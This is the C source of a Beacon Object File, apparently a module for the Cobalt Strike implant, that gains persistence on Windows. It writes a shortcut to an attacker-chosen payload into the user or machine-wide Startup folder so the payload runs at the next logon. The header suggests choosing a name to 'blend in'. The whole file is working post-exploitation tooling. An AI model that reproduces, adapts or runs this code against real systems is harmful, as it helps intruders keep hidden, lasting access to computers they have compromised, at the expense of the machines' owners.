/*
 * bof-startup-lnk <target> [arguments] [name] [user|all] [working-dir]
 *
 * Drop a shortcut into a Startup folder so it runs at the next interactive
 * logon:
 *   user - %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup (current)
 *   all  - %ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup
 *
 * The shortcut is written with the ShellLink COM object (no child process).
 * The default name is derived from the target executable; pass an explicit
 * name to blend in.  This only creates the artifact; the payload must already
 * exist at the target path.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static const GUID SL_CLSID_ShellLink =
    { 0x00021401, 0x0000, 0x0000,
      { 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 } };
static const GUID SL_IID_IShellLinkA =
    { 0x000214ee, 0x0000, 0x0000,
      { 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 } };
static const GUID SL_IID_IPersistFile =
    { 0x0000010b, 0x0000, 0x0000,
      { 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 } };

static const char *basename_of(const char *path, char *out, int outsz)
{
    int i, last = -1, n;

    for (i = 0; path[i]; i++)
        if (path[i] == '\\' || path[i] == '/') last = i;
    path += last + 1;
    n = bof_strlen(path);
    if (n > outsz - 1) n = outsz - 1;
    bof_memcpy(out, path, n);
    out[n] = 0;
    return out;
}

void go(char *args, int alen)
{
    datap parser;
    char *target = "", *cargs = "", *name = "", *scope = "", *workdir = "";
    char bufs[5][1024];
    int i, len, all_users = 0;
    char folder[1024], path[1200], leaf[256];
    char env[1024];
    wchar_t wpath[1200];
    HRESULT hr;
    int initialized = 0;
    IShellLinkA *sl = NULL;
    IPersistFile *pf = NULL;

    for (i = 0; i < 5; i++) bufs[i][0] = 0;
    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        for (i = 0; i < 5; i++) {
            char *s = BeaconDataExtract(&parser, &len);
            if (s) bof_strncpy(bufs[i], s, sizeof(bufs[i]));
        }
        target = bufs[0]; cargs = bufs[1]; name = bufs[2];
        scope = bufs[3]; workdir = bufs[4];
    }

    if (!target[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: startup-lnk <target> [arguments] [name] [user|all] [working-dir]\n");
        return;
    }
    all_users = (bof_stricmp(scope, "all") == 0 ||
                 bof_stricmp(scope, "machine") == 0);

    env[0] = 0;
    if (all_users) {
        if (!KERNEL32$GetEnvironmentVariableA("ProgramData", env, sizeof(env)) ||
            !env[0]) {
            bof_error_text("ProgramData",
                           "the ProgramData environment variable is not set");
            return;
        }
        bof_snprintf(folder, sizeof(folder),
                     "%s\\Microsoft\\Windows\\Start Menu\\Programs\\Startup", env);
    } else {
        if (!KERNEL32$GetEnvironmentVariableA("APPDATA", env, sizeof(env)) ||
            !env[0]) {
            bof_error_text("APPDATA",
                           "the APPDATA environment variable is not set");
            return;
        }
        bof_snprintf(folder, sizeof(folder),
                     "%s\\Microsoft\\Windows\\Start Menu\\Programs\\Startup", env);
    }

    if (!name[0]) {
        basename_of(target, leaf, sizeof(leaf));
        if (!leaf[0]) bof_strcpy(leaf, "startup.lnk");
        else {
            int n = bof_strlen(leaf);
            if (n < 4 || bof_stricmp(leaf + n - 4, ".lnk") != 0) {
                if (n > (int)sizeof(leaf) - 5) n = sizeof(leaf) - 5;
                leaf[n] = 0;
                bof_strncat(leaf, ".lnk", sizeof(leaf) - n - 1);
            }
        }
    } else {
        bof_strncpy(leaf, name, sizeof(leaf));
    }

    bof_snprintf(path, sizeof(path), "%s\\%s", folder, leaf);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ startup shortcut ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] scope : %s\n",
                 all_users ? "all users (ProgramData)" : "current user (APPDATA)");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] lnk   : %s\n", path);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target: %s %s\n", target, cargs);

    hr = OLE32$CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (SUCCEEDED(hr)) initialized = 1;

    hr = OLE32$CoCreateInstance(&SL_CLSID_ShellLink, NULL,
                                CLSCTX_INPROC_SERVER, &SL_IID_IShellLinkA,
                                (void **)&sl);
    if (FAILED(hr) || !sl) {
        bof_error_hresult("CoCreateInstance(ShellLink)", hr,
                          "the shell link COM object is unavailable");
        goto done;
    }

    sl->lpVtbl->SetPath(sl, target);
    if (cargs[0])   sl->lpVtbl->SetArguments(sl, cargs);
    if (workdir[0]) sl->lpVtbl->SetWorkingDirectory(sl, workdir);
    sl->lpVtbl->SetIconLocation(sl, target, 0);
    sl->lpVtbl->SetDescription(sl, "Startup shortcut");

    hr = sl->lpVtbl->QueryInterface(sl, &SL_IID_IPersistFile, (void **)&pf);
    if (FAILED(hr) || !pf) {
        bof_error_hresult("QueryInterface(IPersistFile)", hr,
                          "cannot persist the shortcut");
        goto done;
    }

    bof_a2w(path, wpath, 1200);
    hr = pf->lpVtbl->Save(pf, wpath, TRUE);
    if (SUCCEEDED(hr)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] shortcut written\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] it will execute at the next %s logon\n",
                     all_users ? "interactive user" : "logon of this user");
    } else {
        bof_error_hresult("IPersistFile::Save", hr,
                          "cannot write into the Startup folder (check access)");
        bof_error_context("path", path);
    }

done:
    if (pf) pf->lpVtbl->Release(pf);
    if (sl) sl->lpVtbl->Release(sl);
    if (initialized) OLE32$CoUninitialize();
}
